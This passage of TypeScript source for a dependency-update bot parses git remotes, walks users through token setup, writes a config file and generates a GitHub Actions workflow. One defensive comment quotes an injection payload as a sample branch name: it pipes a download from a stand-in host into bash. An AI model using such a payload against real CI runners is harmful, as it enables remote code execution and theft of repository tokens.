 * parseRemote('https://git.acme.com/team/app', 'gitlab')
 * // { owner: 'team', name: 'app', provider: 'gitlab', apiUrl: 'https://git.acme.com/api/v4' }
 * ```
 */
export function parseRemote(remoteUrl: string, provider?: Provider): RepositoryInfo | null {
  const address = remoteAddress(remoteUrl)
  const platform = address && (provider ?? providerOf(address.host))
  if (!address || !platform)
    return null

  const segments = address.path.replace(/\/+$/, '').replace(/\.git$/, '').split('/').filter(Boolean)
  const name = segments.pop()
  if (!name || segments.length === 0)
    return null

  const apiUrl = apiUrlOf(platform, address)
  return { owner: segments.join('/'), name, provider: platform, ...(apiUrl ? { apiUrl } : {}) }
}

/** What ssh would do to connect to a host, without connecting. */
async function sshConfig(host: string): Promise<string> {
  const ssh = Bun.spawn(['ssh', '-G', host], { env: process.env, stdin: 'ignore', stdout: 'pipe', stderr: 'ignore', timeout: 5000 })
  return new Response(ssh.stdout).text()
}

/** `origin`, with an alias from `~/.ssh/config` replaced by the host it stands for. */
async function originUrl(cwd: string): Promise<string | null> {
  const remote = (await runGit(['remote', 'get-url', 'origin'], cwd).catch(() => '')).trim()
  const address = remoteAddress(remote)
  if (!address?.isSsh || providerOf(address.host) || address.host.startsWith('-'))
    return remote || null

  const config = await sshConfig(address.host).catch(() => '')
  const host = /^hostname (\S+)$/m.exec(config)?.[1]
  return host ? `ssh://git@${host}/${address.path.replace(/^\/+/, '')}` : remote
}

/**
 * The repository the current directory is a checkout of.
 *
 * @param provider - Platform of a server whose name does not say
 * @param cwd - Directory inside the checkout
 */
export async function detectRepository(provider?: Provider, cwd: string = process.cwd()): Promise<RepositoryInfo | null> {
  const remote = await originUrl(cwd)
  return remote ? parseRemote(remote, provider) : null
}

/** Whether `origin` is on github.com; without a remote to tell, it probably will be. */
async function isHostedOnGitHubCom(): Promise<boolean> {
  const remote = await originUrl(process.cwd())
  return remote === null || /^(?:ssh\.)?github\.com$/.test(remoteAddress(remote)?.host ?? '')
}

/** The web address of the GitHub a repository is on. */
function gitHubServerFor({ owner, name, apiUrl }: RepositoryInfo): string {
  return getGitHubServerUrl({ repository: { provider: 'github', owner, name, apiUrl } })
}

export async function guideTokenCreation(repoInfo: RepositoryInfo): Promise<void> {
  getDefaultLogger().info(`\n🔑 Personal Access Token Setup Guide:`)
  getDefaultLogger().info(`\n📋 Step 1: Create the Token`)
  getDefaultLogger().info(`1. Go to ${gitHubServerFor(repoInfo)}/settings/tokens`)
  getDefaultLogger().info(`2. Click "Generate new token (classic)"`)
  getDefaultLogger().info(`3. Give it a descriptive name (e.g., "buddy-${repoInfo.name}")`)
  getDefaultLogger().info(`4. Set expiration (recommended: 90 days or custom)`)
  getDefaultLogger().info(`5. Select required scopes:`)
  getDefaultLogger().info(`   ✅ repo (Full control of private repositories)`)
  getDefaultLogger().info(`   ✅ workflow (Update GitHub Action workflows)`)
  getDefaultLogger().info(`6. Click "Generate token"`)
  getDefaultLogger().info(`7. ⚠️  Copy the token immediately (you won't see it again!)`)

  getDefaultLogger().info(`\n📋 Step 2: Configure the Secret`)
  getDefaultLogger().info(`Choose one of these options:`)
  getDefaultLogger().info(`\n🏢 Option A: Organization Secret (Recommended for multiple repos)`)
  getDefaultLogger().info(`   - Go to: ${gitHubServerFor(repoInfo)}/organizations/${repoInfo.owner}/settings/secrets/actions`)
  getDefaultLogger().info(`   - Click "New organization secret"`)
  getDefaultLogger().info(`   - Name: BUDDY_TOKEN`)
  getDefaultLogger().info(`   - Value: your_generated_token`)
  getDefaultLogger().info(`   - Repository access: Selected repositories or All repositories`)

  getDefaultLogger().info(`\n📦 Option B: Repository Secret (For this repository only)`)
  getDefaultLogger().info(`   - Go to: ${gitHubServerFor(repoInfo)}/${repoInfo.owner}/${repoInfo.name}/settings/secrets/actions`)
  getDefaultLogger().info(`   - Click "New repository secret"`)
  getDefaultLogger().info(`   - Name: BUDDY_TOKEN`)
  getDefaultLogger().info(`   - Value: your_generated_token`)
  getDefaultLogger().info(`   - Click "Add secret"`)

  getDefaultLogger().info(`\n💡 The workflows will automatically use BUDDY_TOKEN if available, otherwise fall back to GITHUB_TOKEN`)
}

export async function confirmTokenSetup(): Promise<{ hasCustomToken: boolean, needsGuide: boolean }> {
  getDefaultLogger().info('\n🔑 GitHub Token Configuration:')
  getDefaultLogger().info('Buddy can work with:')
  getDefaultLogger().info('  • Organization secrets (GITHUB_TOKEN or custom PAT)')
  getDefaultLogger().info('  • Repository secrets (custom PAT)')
  getDefaultLogger().info('  • Default GITHUB_TOKEN (limited permissions)')
  getDefaultLogger().info('')

  const tokenChoice = await select({
    message: 'How would you like to configure GitHub authentication?',
    options: [
      {
        label: 'Use organization/repository secrets',
        hint: 'I have already configured PAT as an organization or repository secret',
        value: 'existing-secret',
      },
      {
        label: 'Set up a new Personal Access Token',
        hint: 'Guide me through creating and configuring a new PAT',
        value: 'new-pat',
      },
      {
        label: 'Use default GITHUB_TOKEN only',
        hint: 'Limited functionality - workflow updates won\'t work',
        value: 'default-token',
      },
    ],
    initialValue: 'existing-secret',
  })

  // Handle user cancellation
  if (typeof tokenChoice !== 'string') {
    getDefaultLogger().info('Using default GITHUB_TOKEN (limited functionality)')
    return { hasCustomToken: false, needsGuide: false }
  }

  switch (tokenChoice) {
    case 'existing-secret':
      return { hasCustomToken: true, needsGuide: false }
    case 'new-pat':
      return { hasCustomToken: true, needsGuide: true }
    case 'default-token':
    default:
      return { hasCustomToken: false, needsGuide: false }
  }
}

export async function guideRepositorySettings(repoInfo: RepositoryInfo): Promise<void> {
  getDefaultLogger().info(`\n🔧 To configure GitHub Actions permissions:`)
  getDefaultLogger().info(`1. Go to your repository settings (${gitHubServerFor(repoInfo)}/${repoInfo.owner}/${repoInfo.name}/settings/actions)`)
  getDefaultLogger().info(`2. Under "Workflow permissions":`)
  getDefaultLogger().info(`   ✅ Select "Read and write permissions"`)
  getDefaultLogger().info(`   ✅ Check "Allow GitHub Actions to create and approve pull requests"`)
  getDefaultLogger().info(`3. Click "Save"`)
  getDefaultLogger().info(`4. This allows Buddy to create PRs and update issues.\n`)
}

/**
 * Render a preset value as source the generated config can contain.
 *
 * Hand-rolled rather than `JSON.stringify`, which emits double quotes and no
 * trailing commas — both of which the project's own lint rules reject in the
 * very file setup just wrote.
 *
 * @param value - Value to render
 * @param indent - Column the value starts at, so nested braces line up
 * @returns TypeScript source for the value
 */
function escapeTsString(value: string): string {
  return value
    .replace(/\\/g, '\\\\')
    .replace(/\u0027/g, '\\\u0027')
    .replace(/\r/g, '\\r')
    .replace(/\n/g, '\\n')
}

function formatTsKey(key: string): string {
  return /^[A-Za-z_$][\w$]*$/.test(key) ? key : `'${escapeTsString(key)}'`
}

function renderPresetValue(value: unknown, indent: number): string {
  const pad = ' '.repeat(indent)
  const inner = ' '.repeat(indent + 2)

  if (Array.isArray(value)) {
    if (value.length === 0)
      return '[]'

    return `[\n${value.map(item => `${inner}${renderPresetValue(item, indent + 2)},`).join('\n')}\n${pad}]`
  }

  if (value && typeof value === 'object') {
    const entries = Object.entries(value)
    if (entries.length === 0)
      return '{}'

    return `{\n${entries.map(([key, nested]) => `${inner}${formatTsKey(key)}: ${renderPresetValue(nested, indent + 2)},`).join('\n')}\n${pad}}`
  }

  return typeof value === 'string' ? `'${escapeTsString(value)}'` : String(value)
}

/**
 * Narrow a preset's custom workflows to what `BuddyConfig` can hold.
 *
 * The presets carry `autoMergeStrategy` per workflow and the config has no
 * field for it — only the global `pullRequest.autoMerge.strategy`. Emitting it
 * would put an excess property in the generated `buddy.config.ts` and fail the
 * type check on a file the user has not written a line of.
 *
 * @param preset - The preset being generated
 * @returns Custom workflows in the shape the config declares
 */
function presetCustomWorkflows(preset: WorkflowPreset): Array<Record<string, unknown>> {
  return (preset.custom ?? []).map(({ name, schedule, strategy, autoMerge }) => ({
    name,
    schedule,
    strategy,
    autoMerge,
  }))
}

/**
 * The schedules of a custom preset, as {@link generateConfigFile} recorded them.
 *
 * @param config - The project's configuration
 * @returns Schedules for {@link WorkflowPreset.custom}
 */
export function customSchedulesOf(config: BuddyConfig): WorkflowPreset['custom'] {
  return (config.workflows?.custom ?? []).map(({ name, schedule, strategy, autoMerge }) => ({
    name,
    schedule,
    strategy: strategy ?? 'all',
    autoMerge: autoMerge ?? false,
  }))
}

/** Another tool's settings, as the parts of a Buddy config they map onto. */
export interface MigratedConfig {
  /** Preset to use unless one was asked for */
  preset?: string
  packages: Pick<NonNullable<BuddyConfig['packages']>, 'ignore' | 'ignorePaths' | 'minimumReleaseAge' | 'rules'>
  baseBranch?: string
  maxPRsPerRun?: number
  pullRequest: NonNullable<BuddyConfig['pullRequest']>
}

/**
 * Combine what was migrated from every tool into config settings.
 *
 * @param results - The migrations, most important first
 * @returns The settings, or `undefined` when nothing was migrated
 * @example
 * ```ts
 * const migrated = toMigratedConfig([await migrator.migrateFromRenovate('renovate.json')])
 * await generateConfigFile(repository, false, preset, { migrated })
 * ```
 */
export function toMigratedConfig(results: MigrationResult[]): MigratedConfig | undefined {
  const settings = results.filter(result => result.configFound).map(result => result.migratedSettings)
  if (settings.length === 0)
    return undefined

  const combine = (pick: (from: MigratedSettings) => string[] | undefined): string[] =>
    [...new Set(settings.flatMap(from => pick(from) ?? []))]
  const list = <K extends string>(key: K, values: string[]): Partial<Record<K, string[]>> =>
    values.length > 0 ? { [key]: values } as Record<K, string[]> : {}

  const rules = settings.flatMap(from => from.packages?.rules ?? [])
  const reviewers = combine(from => from.reviewers)
  const global = settings.find(from => from.autoMerge)?.autoMerge
  // Renovate lets a rule merge what the global setting does not, and here the
  // global setting has to be on for a rule to count. No conditions: the rules decide.
  const isLeftToRules = !global?.enabled && rules.some(rule => rule.autoMerge)
  const autoMerge = isLeftToRules ? { strategy: 'squash', ...global, enabled: true } : global
  const preset = settings.find(from => from.schedule)?.schedule?.preset
  const first = <K extends 'baseBranch' | 'maxPRsPerRun' | 'minimumReleaseAge'>(key: K): Partial<Pick<MigratedSettings, K>> => {
    const value = settings.find(from => from[key] !== undefined)?.[key]
    return value === undefined ? {} : { [key]: value } as Pick<MigratedSettings, K>
  }

  return {
    ...(preset ? { preset } : {}),
    ...first('baseBranch'),
    ...first('maxPRsPerRun'),
    packages: {
      ignore: combine(from => [...(from.ignore ?? []), ...(from.packages?.ignore ?? [])]),
      ...list('ignorePaths', combine(from => from.ignorePaths)),
      ...first('minimumReleaseAge'),
      ...(rules.length > 0 ? { rules } : {}),
    },
    pullRequest: {
      ...list('labels', combine(from => from.labels)),
      ...list('assignees', combine(from => from.assignees)),
      // Both tools name a team by its organisation or with a prefix.
      ...list('reviewers', reviewers.filter(reviewer => !isTeam(reviewer))),
      ...list('teamReviewers', reviewers.filter(isTeam).map(reviewer => reviewer.replace(/^.*[:/]/, ''))),
      ...(autoMerge
        ? {
            autoMerge: {
              enabled: autoMerge.enabled,
              strategy: autoMerge.strategy === 'rebase' ? 'rebase' : autoMerge.strategy === 'merge-commit' ? 'merge' : 'squash',
              // Neither tool limits a global setting to some updates; rules do.
              ...(autoMerge.enabled ? { conditions: isLeftToRules ? [] : ['all'] } : {}),
            },
          }
        : {}),
    },
  }
}

function isTeam(reviewer: string): boolean {
  return reviewer.startsWith('team:') || reviewer.includes('/')
}

/**
 * Settings for the pull requests Buddy opens.
 *
 * A preset's auto-merge is restricted to patch updates deliberately. The preset
 * carries a bare boolean, and the two presets that set it — Security Focused
 * and High Frequency — both describe auto-merging *patches* rather than
 * everything. What a migrated configuration said about it wins.
 */
function pullRequestSettings(preset: WorkflowPreset, migrated?: MigratedConfig): NonNullable<BuddyConfig['pullRequest']> {
  return {
    ...(preset.autoMerge ? { autoMerge: { enabled: true, strategy: 'squash', conditions: ['patch-only'] } } : {}),
    ...migrated?.pullRequest,
  }
}

/** How to write the generated config. */
export interface GenerateConfigOptions {
  /** Settings taken over from another tool */
  migrated?: MigratedConfig
  /** Replace a config that already exists */
  overwrite?: boolean
}

/**
 * Write a Buddy config for a repository.
 *
 * @param repoInfo - The repository it is for
 * @param hasCustomToken - Whether a `BUDDY_TOKEN` secret is used
 * @param preset - Workflow preset the defaults come from
 * @param options - Migrated settings, and whether to replace an existing config
 * @returns Whether a config was written; an existing one is kept by default
 */
export async function generateConfigFile(
  repoInfo: RepositoryInfo,
  hasCustomToken: boolean,
  preset: WorkflowPreset = getWorkflowPreset('standard'),
  options: GenerateConfigOptions = {},
): Promise<boolean> {
  const existing = findConfigFile()
  if (existing && !options.overwrite) {
    getDefaultLogger().info(`✅ Kept your existing ${existing}.`)
    return false
  }

  const { migrated } = options
  const pullRequest = pullRequestSettings(preset, migrated)
  const { ignore = [], ignorePaths = [], minimumReleaseAge, rules } = migrated?.packages ?? {}
  const configContent = `import type { BuddyConfig } from '@buddysh/buddy'

const config: BuddyConfig = {
  repository: {
    owner: '${escapeTsString(repoInfo.owner)}',
    name: '${escapeTsString(repoInfo.name)}',
    provider: '${escapeTsString(repoInfo.provider ?? 'github')}',${repoInfo.apiUrl ? `\n    apiUrl: '${escapeTsString(repoInfo.apiUrl)}',` : ''}${migrated?.baseBranch ? `\n    baseBranch: '${escapeTsString(migrated.baseBranch)}',` : ''}
    ${hasCustomToken ? '// token: process.env.BUDDY_TOKEN,' : '// Uses GITHUB_TOKEN by default'}
  },
  dashboard: {
    enabled: true,
    title: 'Dependency Dashboard',
    // issueNumber: undefined, // Auto-generated
  },
  workflows: {
    enabled: true,
    outputDir: '.github/workflows',
    templates: ${renderPresetValue(preset.templates, 4)},
    custom: ${renderPresetValue(presetCustomWorkflows(preset), 4)},
  },${Object.keys(pullRequest).length > 0 ? `\n  pullRequest: ${renderPresetValue(pullRequest, 2)},` : ''}
  packages: {
    strategy: '${preset.strategy}',
    ignore: ${ignore.length > 0
      ? renderPresetValue(ignore, 4)
      : `[
      // Add packages to ignore here
      // Example: '@types/node', 'eslint'
    ]`},
    ignorePaths: ${ignorePaths.length > 0
      ? renderPresetValue(ignorePaths, 4)
      : `[
      // Add file/directory paths to ignore using glob patterns
      // Example: 'packages/test-*/**', '**/*test-envs/**', 'apps/legacy/**'
    ]`},${minimumReleaseAge ? `\n    minimumReleaseAge: ${minimumReleaseAge},` : ''}${rules ? `\n    rules: ${renderPresetValue(rules, 4)},` : ''}
  },${migrated?.maxPRsPerRun ? `\n  maxPRsPerRun: ${migrated.maxPRsPerRun},` : ''}
  verbose: false,
}

export default config
`

  // In a Stacks project, root `buddy.config.ts` collides with the Stacks CLI's
  // own configuration schema — write `config/buddy-bot.ts` instead so both tools
  // coexist cleanly. Non-Stacks repos get the standard root `buddy.config.ts`.
  const stacksRepo = isStacksProject()
  // Replacing means the file that is read, unless setup could not write it.
  const configPath = existing?.endsWith('.ts') ? existing : stacksRepo ? 'config/buddy-bot.ts' : 'buddy.config.ts'
  if (stacksRepo)
    fs.mkdirSync('config', { recursive: true })
  fs.writeFileSync(configPath, configContent)
  getDefaultLogger().info(`✅ Created ${configPath} with your repository settings.`)
  getDefaultLogger().info(`💡 You can edit this file to customize Buddy's behavior.`)
  getDefaultLogger().info(`🔧 The TypeScript config provides better IntelliSense and type safety.\n`)
  return true
}

/**
 * Cron for the daily orphan-branch and obsolete-pull-request sweep.
 *
 * Not preset-driven: housekeeping is the same job whatever cadence a project
 * wants for its updates, and a preset that turned it off would silently let
 * stale branches pile up.
 */
const CLEANUP_SCHEDULE = '0 4 * * *'

/** Cron for the weekly dependency-health report. */
const REPORT_SCHEDULE = '0 9 * * 1'

/** A job a scheduled tick can start. */
export type ScheduledJob = 'update' | 'dashboard' | 'check' | 'report'

/** One cron expression and everything it starts. */
export interface ScheduleEntry {
  cron: string
  jobs: ScheduledJob[]
  /** Strategy an `update` tick runs with; absent falls back to the preset default */
  updateStrategy?: string
}

/**
 * Work out which jobs each scheduled tick should start.
 *
 * The generated workflow names its cron expressions twice — once in the
 * `schedule:` trigger list and once in the `determine-jobs` step that matches
 * `github.event.schedule` to decide what to run. Those two have to agree
 * exactly, and a cron declared in one but not the other produces a workflow
 * that starts and does nothing. Deriving both from this plan makes that
 * particular drift impossible rather than merely unlikely.
 *
 * Two properties matter and neither is obvious from the preset data:
 *
 * - **A shared cron runs every job that asked for it.** Most presets give
 *   updates and the dashboard the same expression, and a naive if/elif chain
 *   would let the first branch win and drop the other job entirely.
 * - **`manual` means no schedule**, not a cron expression. The `testing` and
 *   `custom` presets use it, and emitting it verbatim yields YAML that GitHub
 *   refuses to parse.
 *
 * @param preset - The workflow preset being generated
 * @returns Distinct cron expressions, each with the jobs it starts
 * @example
 * ```ts
 * schedulePlan(getWorkflowPreset('standard'))
 * // [{ cron: '0 9 * * 1,3,5', jobs: ['update', 'dashboard'] }, ...]
 * ```
 */
export function schedulePlan(preset: WorkflowPreset): ScheduleEntry[] {
  const byCron = new Map<string, ScheduledJob[]>()
  const strategyByCron = new Map<string, string>()

  const add = (schedule: string | undefined, job: ScheduledJob, strategy?: string): void => {
    const cron = schedule && expandCron(schedule)
    if (!cron || cron === 'manual')
      return

    const jobs = byCron.get(cron) ?? []
    if (!jobs.includes(job))
      jobs.push(job)

    byCron.set(cron, jobs)

    if (job === 'update' && strategy && !strategyByCron.has(cron))
      strategyByCron.set(cron, strategy)
  }

  add(preset.schedules.updates, 'update', preset.strategy)
  // The preset's custom cadences are real schedule slots, each with its own
  // strategy — this is what lets a preset deliver "daily patch, weekly minor,
  // monthly major" instead of one cron proposing everything.
  for (const custom of preset.custom ?? [])
    add(custom.schedule, 'update', custom.strategy)
  add(preset.schedules.dashboard, 'dashboard')
  add(CLEANUP_SCHEDULE, 'check')
  add(REPORT_SCHEDULE, 'report')

  return [...byCron].map(([cron, jobs]) => ({
    cron,
    jobs,
    ...(strategyByCron.has(cron) ? { updateStrategy: strategyByCron.get(cron) } : {}),
  }))
}

/** What each job is for, so the generated YAML explains its own schedule. */
const JOB_PURPOSE: Record<ScheduledJob, string> = {
  update: 'check for dependency updates',
  dashboard: 'refresh the dependency dashboard',
  check: 'sweep orphaned branches and obsolete pull requests',
  report: 'publish the dependency-health report',
}

/** Render the `schedule:` trigger list. */
function renderScheduleTriggers(plan: ScheduleEntry[]): string {
  return plan
    .map(({ cron, jobs }) => [
      `    # ${jobs.map(job => JOB_PURPOSE[job]).join(', then ')}`,
      `    - cron: '${cron}'`,
    ].join('\n'))
    .join('\n')
}

/**
 * Render the `determine-jobs` branch that reads a scheduled tick.
 *
 * A `case` rather than an if/elif chain, because a cron shared by several jobs
 * has to start all of them.
 */
function renderScheduleDispatch(plan: ScheduleEntry[]): string {
  if (plan.length === 0)
    return '            echo "ℹ️ No scheduled jobs are configured"'

  const branches = plan.map(({ cron, jobs, updateStrategy }) => [
    `              "${cron}")`,
    ...jobs.map(job => `                echo "run_${job}=true" >> $GITHUB_OUTPUT`),
    ...(updateStrategy ? [`                echo "update_strategy=${updateStrategy}" >> $GITHUB_OUTPUT`] : []),
    '                ;;',
  ].join('\n'))

  return [
    '            case "$SCHEDULE" in',
    ...branches,
    '            esac',
  ].join('\n')
}

/** What a generated workflow depends on besides its preset. */
export interface UnifiedWorkflowOptions {
  /** Whether the repository is on github.com, which knows more than Enterprise Server (default: true) */
  isGitHubCom?: boolean
  /** Notification settings, whose credentials the steps need */
  notifications?: NotificationConfig
  /** Whether `issues.quickLinks` is on, so that a new issue has to start a run */
  issueLinks?: boolean
  /** Whether `ai.review.labels` decides about reviews, so that adding one has to start a run */
  reviewLabels?: boolean
}

/**
 * Generate the workflow that runs everything Buddy does on GitHub.
 *
 * @param _hasCustomToken - Kept for compatibility; the workflow reads the secret at run time
 * @param preset - Schedule and strategy
 * @param options - What else the workflow depends on
 * @returns YAML to write to `.github/workflows/buddy.yml`
 */
export function generateUnifiedWorkflow(
  _hasCustomToken: boolean,
  preset: WorkflowPreset = getWorkflowPreset('standard'),
  options: UnifiedWorkflowOptions = {},
): string {
  const plan = schedulePlan(preset)
  const dryRun = preset.dryRun
    ? `github.event.inputs.dry_run || github.event_name == 'schedule' && 'true' || 'false'`
    : `github.event.inputs.dry_run || 'false'`
  // For the steps that report what they did.
  const notificationEnv = notificationEnvEntries(options.notifications, 10)
  // Enterprise Server may not know this key, and rejects a workflow with one it
  // does not. There, a second waiting job still replaces the first.
  const queue = options.isGitHubCom === false ? '' : '\n      queue: max'

  return `name: Buddy

on:
  # Rebase checkbox: fires instantly when a PR body is edited (e.g. checkbox ticked).
  # No polling needed — this replaces the old every-minute cron for rebase detection.
  # Deliberately pull_request, NOT pull_request_target: review runs static
  # analyzers over the checked-out tree, and pull_request_target would run that
  # against a fork's code with write permissions and secrets in scope. The cost
  # is that reviews on fork pull requests need a token with more than the
  # default read-only fork permissions.
  pull_request:
    types: [edited, opened, ready_for_review, synchronize, closed${options.reviewLabels ? ', labeled' : ''}]

  # Dashboard checkboxes: same idea, fired when the dashboard issue is edited.
  # The determine-jobs step filters to the dashboard issue and ignores the
  # bot's own edits, so unticking a handled box cannot re-trigger the workflow.
  issues:
    types: [edited${options.issueLinks ? ', opened' : ''}]

  # @buddy commands. The guard below terminates in seconds for the
  # overwhelming majority of comments, which never mention the bot, so ordinary
  # discussion costs no meaningful Actions time.
  issue_comment:
    types: [created]

  pull_request_review_comment:
    types: [created]

  # Repair a failing run on a buddy pull request. GitHub ignores this trigger
  # unless it names workflows, so it names every one but this.
  workflow_run:
    workflows: ['**', '!Buddy']
    types: [completed]
    branches: ['buddy/**']

  # Generated from the chosen preset. The matcher in \`determine-jobs\` is built
  # from the same plan, so a cron declared here always has something to run.
  schedule:
${renderScheduleTriggers(plan)}

  workflow_dispatch: # Manual trigger
    inputs:
      job:
        description: Which job to run
        required: false
        default: all
        type: choice
        options:
          - all
          - check
          - update
          - dashboard
      # Update job inputs
      strategy:
        description: Update strategy
        required: false
        default: ${preset.strategy}
        type: choice
        options:
          - all
          - major
          - minor
          - patch
      packages:
        description: Specific packages (comma-separated)
        required: false
        type: string
      # Dashboard job inputs
      title:
        description: Custom dashboard title
        required: false
        type: string
      issue_number:
        description: Specific issue number to update
        required: false
        type: string
      # Read in three places by the dashboard job, but never declared here, so
      # the \`|| 'true'\` fallback always won and the toggle was unreachable
      # from the Actions UI. Declared as a boolean default-true to match that
      # fallback: unchecking it now yields the string 'false', which is truthy
      # to \`||\` and so survives to the step.
      pin:
        description: Pin the dashboard issue
        required: false
        default: true
        type: boolean
      # Common inputs
      dry_run:
        description: Dry run (preview only)
        required: false
        default: false
        type: boolean
      verbose:
        description: Enable verbose logging
        required: false
        default: true
        type: boolean

# Steps get the tokens they need, rather than all of them: a job on a pull
# request installs dependencies the pull request chose.
#
# GITHUB_TOKEN makes commits and PRs, so contributions are attributed to
# github-actions[bot] instead of a personal account.
# BUDDY_TOKEN (a PAT with 'repo' and 'workflow' scopes) is used for
# workflow file updates, and to open the PR when the repository does not let
# GitHub Actions create pull requests. Create one at: https://github.com/settings/tokens
permissions:
  contents: write
  pull-requests: write
  issues: write
  actions: read
  checks: read
  statuses: read

# There is no concurrency group for the whole workflow. GitHub cancels a run that
# waits in a group as soon as another one arrives, so a comment could discard a
# scheduled update. The jobs that need one have their own.

jobs:
  # Job to determine which jobs should run based on trigger
  determine-jobs:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    outputs:
      run_check: \${{ steps.determine.outputs.run_check }}
      run_update: \${{ steps.determine.outputs.run_update }}
      run_dashboard: \${{ steps.determine.outputs.run_dashboard }}
      run_command: \${{ steps.determine.outputs.run_command }}
      run_review: \${{ steps.determine.outputs.run_review }}
      run_fixci: \${{ steps.determine.outputs.run_fixci }}
      run_report: \${{ steps.determine.outputs.run_report }}
      run_touch: \${{ steps.determine.outputs.run_touch }}
      run_issue: \${{ steps.determine.outputs.run_issue }}
      update_strategy: \${{ steps.determine.outputs.update_strategy }}
    steps:
      - name: Determine which jobs to run
        id: determine
        # A PR branch name is attacker-chosen text. Interpolated straight into
        # the script below, a branch called \`x";curl evil.sh|bash;"\` executed
        # in the runner — and this workflow carries BUDDY_TOKEN (a PAT with
        # repo and workflow scopes) in its environment, which a same-repo PR
        # does receive. Passing these through \`env\` keeps them as shell values
        # that are never parsed as script.
        env:
          EVENT_ACTION: \${{ github.event.action }}
          SCHEDULE: \${{ github.event.schedule }}
          PR_ACTOR: \${{ github.actor }}
          PR_BRANCH: \${{ github.event.pull_request.head.ref }}
          WORKFLOW_RUN_BRANCH: \${{ github.event.workflow_run.head_branch }}
          WORKFLOW_RUN_CONCLUSION: \${{ github.event.workflow_run.conclusion }}
          WORKFLOW_RUN_REPOSITORY: \${{ github.event.workflow_run.head_repository.full_name }}
          ISSUE_TITLE: \${{ github.event.issue.title }}
          # Asked here rather than of the text itself, which can be longer than
          # an environment variable may be.
          IS_DASHBOARD: \${{ contains(github.event.issue.body, 'buddy:dashboard') }}
          MENTIONS_BUDDY: \${{ contains(github.event.comment.body, '@buddy') }}
          HAS_TOUCHES: \${{ contains(github.event.pull_request.body, 'buddy:touches') }}
          HAS_QUICK_LINKS: \${{ contains(github.event.issue.body, 'buddy:quick-links') }}
          IS_OWN_BRANCH: \${{ github.event.pull_request.head.repo.full_name == github.repository }}
          HAS_AI_KEY: \${{ secrets.ANTHROPIC_API_KEY != '' || secrets.OPENAI_API_KEY != '' || secrets.GOOGLE_API_KEY != '' || secrets.OPENROUTER_API_KEY != '' }}
          INPUT_JOB: \${{ github.event.inputs.job || 'all' }}
        run: |
          # Default to not running any jobs
          echo "run_check=false" >> \$GITHUB_OUTPUT
          echo "run_update=false" >> \$GITHUB_OUTPUT
          echo "run_dashboard=false" >> \$GITHUB_OUTPUT
          echo "run_command=false" >> \$GITHUB_OUTPUT
          echo "run_review=false" >> \$GITHUB_OUTPUT
          echo "run_fixci=false" >> \$GITHUB_OUTPUT
          echo "run_report=false" >> \$GITHUB_OUTPUT
          echo "run_touch=false" >> \$GITHUB_OUTPUT
          echo "run_issue=false" >> \$GITHUB_OUTPUT

          if [ "\${{ github.event_name }}" = "pull_request" ] && ( [ "\$EVENT_ACTION" = "opened" ] || [ "\$EVENT_ACTION" = "ready_for_review" ] || [ "\$EVENT_ACTION" = "synchronize" ]${options.reviewLabels ? ' || [ "\$EVENT_ACTION" = "labeled" ]' : ''} ); then
            # Opened, marked ready, or pushed to — review it. Draft handling and
            # title/author filters live in config, which \`buddy review --auto\` reads.
            echo "run_review=true" >> \$GITHUB_OUTPUT
            echo "ℹ️ Pull request \$EVENT_ACTION — reviewing"
          elif [ "\${{ github.event_name }}" = "pull_request" ] && [ "\$EVENT_ACTION" = "edited" ]; then
            # PR body was edited — check if it's a buddy PR with rebase checkbox
            # Only run the check job (lightweight: just scans for the checkbox and rebases)
            ACTOR="\$PR_ACTOR"
            BRANCH="\$PR_BRANCH"

            # Skip if the edit was made by a bot (prevents cascade loops where
            # buddy updates a PR body → fires edited event → re-triggers workflow)
            if [[ "\$ACTOR" == *"[bot]"* ]] || [[ "\$ACTOR" == "github-actions[bot]" ]] || [[ "\$ACTOR" == "buddy" ]]; then
              echo "ℹ️ Skipping — PR edit was made by bot actor: \$ACTOR"
            elif [[ "\$BRANCH" == buddy/* ]]; then
              echo "run_check=true" >> \$GITHUB_OUTPUT
              echo "ℹ️ buddy PR edited by user — running rebase check for branch: \$BRANCH"
            else
              echo "ℹ️ Non-buddy PR edited — skipping (branch: \$BRANCH)"
            fi
          elif [ "\${{ github.event_name }}" = "issues" ] && [ "\$EVENT_ACTION" = "edited" ]; then
            # Dashboard issue edited — a maintainer may have ticked a rebase or
            # manual-run checkbox. The check job reads them and unticks them.
            ACTOR="\$PR_ACTOR"
            TITLE="\$ISSUE_TITLE"

            # The bot unticks handled boxes, which edits the issue. Without this
            # guard that edit would re-trigger the workflow in a loop.
            if [[ "\$ACTOR" == *"[bot]"* ]] || [[ "\$ACTOR" == "github-actions[bot]" ]] || [[ "\$ACTOR" == "buddy" ]]; then
              echo "ℹ️ Skipping — issue edit was made by bot actor: \$ACTOR"
            elif [ "\$IS_DASHBOARD" = "true" ] || [[ "\$TITLE" == *"Dependency Dashboard"* ]]; then
              echo "run_check=true" >> \$GITHUB_OUTPUT
              echo "ℹ️ Dashboard edited by user — running checkbox check"
            else
              echo "ℹ️ Non-dashboard issue edited — skipping (title: \$TITLE)"
            fi
          elif [ "\${{ github.event_name }}" = "workflow_run" ]; then
            # Only act on our own failing runs; a green run has nothing to fix.
            if [ "\$WORKFLOW_RUN_CONCLUSION" != "failure" ]; then
              echo "ℹ️ Run did not fail — nothing to fix"
            elif [ "\$WORKFLOW_RUN_REPOSITORY" != "\$GITHUB_REPOSITORY" ]; then
              echo "ℹ️ Failing run belongs to a fork — skipping"
            elif [[ "\$WORKFLOW_RUN_BRANCH" == buddy/* ]]; then
              echo "run_fixci=true" >> \$GITHUB_OUTPUT
              echo "ℹ️ Failing run on a buddy branch — attempting a fix"
            else
              echo "ℹ️ Failing run on a non-buddy branch — skipping"
            fi
          elif [ "\${{ github.event_name }}" = "issue_comment" ] || [ "\${{ github.event_name }}" = "pull_request_review_comment" ]; then
            # Cheap pre-filter: no mention, no work. This is the guard that
            # keeps ordinary discussion from spending Actions minutes.
            ACTOR="\$PR_ACTOR"

            if [[ "\$ACTOR" == *"[bot]"* ]] || [[ "\$ACTOR" == "github-actions[bot]" ]]; then
              echo "ℹ️ Skipping — comment written by bot actor: \$ACTOR"
            elif [ "\$MENTIONS_BUDDY" = "true" ]; then
              echo "run_command=true" >> \$GITHUB_OUTPUT
              echo "ℹ️ Comment mentions buddy — handling command"
            else
              echo "ℹ️ Comment does not mention buddy — skipping"
            fi
          elif [ "\${{ github.event_name }}" = "workflow_dispatch" ]; then
            JOB="\$INPUT_JOB"
            if [ "\$JOB" = "all" ] || [ "\$JOB" = "check" ]; then
